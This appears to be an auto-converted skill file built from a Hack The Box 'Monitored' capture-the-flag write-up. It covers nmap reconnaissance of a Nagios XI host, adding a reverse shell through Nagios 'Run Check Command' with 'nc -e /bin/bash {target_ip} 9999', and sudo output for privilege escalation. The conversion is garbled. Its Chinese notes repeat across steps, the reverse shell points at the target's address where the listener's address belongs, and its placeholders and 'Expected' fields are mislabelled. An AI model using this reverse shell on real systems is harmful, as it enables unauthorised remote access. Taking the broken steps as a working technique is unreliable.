---
id: challenge-monitored-238cb5
name: Monitored
description: 加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell
category: misc
triggers: [monitored, general, ctf 11]
tools: [nmap, netcat]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-cd1ec91513b1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Monitored

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-cd1ec91513b1.json` (`TECH-A7D87BC5895D052D`)
**Source validation:** `imported`

## When to use

- Monitored
- general
- CTF 11

## Steps

### 1. nmap 信息搜集

并且通过 UDP 扫描，发现 SNMP（161）也在运行

```bash
Nmap scan report for {target_ip}
Host is up (0.13s latency).
Not shown: 65530 closed tcp ports (reset)
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 61e2e7b41b5d46dc3b2f9138e66dc5ff (RSA)
|   256 2973c5a58daa3f60a94aa3e59f675c93 (ECDSA)
|_  256 6d7af9eb8e45c2026ad58d4db3a3376f (ED25519)
80/tcp   open  http       Apache httpd 2.4.56
|_http-title: Did not follow redirect to https://nagios.monitored.htb/
|_http-server-header: Apache/2.4.56 (Debian)
389/tcp  open  ldap       OpenLDAP 2.2.X - 2.3.X
443/tcp  open  ssl/http   Apache httpd 2.4.56 ((Debian))
|_http-title: Nagios XI
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=nagios.monitored.htb/organizationName=Monitored/stateOrProvinceName=Dorset/countryName=UK
| Not valid before: 2023-11-11T21:46:55
|_Not valid after:  2297-08-25T21:46:55
|_http-server-header: Apache/2.4.56 (Debian)
| tls-alpn:
|_  http/1.1
5667/tcp open  tcpwrapped
```

### 2. 探测 web 服务

添加 hosts 记录 尝试直接访问 Documented artifact: {target_ip} nagios.monitored.htb

### 3. 登陆后利用

加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell Documented artifact: Configure -> Commands -> Add New

**Expected:** ┌─[randark@randark-Parrot]─[~/tmp/Hackthebox-Monitored] └──╼ $pwncat-cs -lp 9999 [13:07:28] Welcome to pwncat 🐈! __main__.py:164 [13:14:12] received connection from {target_ip}:53958 bind.py:84 [13:14:14] 0.0.0.0:9999: normalizing shell path manager.py:957 [13:14:16] {target_ip}:53958: registered new host w/ db

### 4. 登陆后利用 (command 2)

加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell

```bash
nc -e /bin/bash {target_ip} 9999
```

**Expected:** ┌─[randark@randark-Parrot]─[~/tmp/Hackthebox-Monitored] └──╼ $pwncat-cs -lp 9999 [13:07:28] Welcome to pwncat 🐈! __main__.py:164 [13:14:12] received connection from {target_ip}:53958 bind.py:84 [13:14:14] 0.0.0.0:9999: normalizing shell path manager.py:957 [13:14:16] {target_ip}:53958: registered new host w/ db

### 5. 登陆后利用 (command 3)

加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell Documented artifact: Monitoring -> Services -> Add New

**Expected:** ┌─[randark@randark-Parrot]─[~/tmp/Hackthebox-Monitored] └──╼ $pwncat-cs -lp 9999 [13:07:28] Welcome to pwncat 🐈! __main__.py:164 [13:14:12] received connection from {target_ip}:53958 bind.py:84 [13:14:14] 0.0.0.0:9999: normalizing shell path manager.py:957 [13:14:16] {target_ip}:53958: registered new host w/ db

### 6. 提权探测

Matching Defaults entries for nagios on localhost: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin User nagios may run the following commands on localhost: (root) NOPASSWD: /etc/init.d/nagios start (root) NOPASSWD: /etc/init.d/nagios stop (root) NOPASSWD: /etc/init.d/nagios restart (root) NOPASSWD: /etc/init.d/nagios reload (root) NOPASSWD: /etc/init.d/nagios status (root) NOPASSWD: /etc/init.d/nagios checkconfig (root) NOPASSWD: /etc/init.d

**Expected:** ## 参考 [Acters/Monitored.sh - Github Gist](https://gist.github.com/Acters/058b0421dba28860afd5559db6a7afee)

## Placeholders to review

`PORT`, `STATE`, `SERVICE`, `VERSION`, `ED25519`, `TLS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
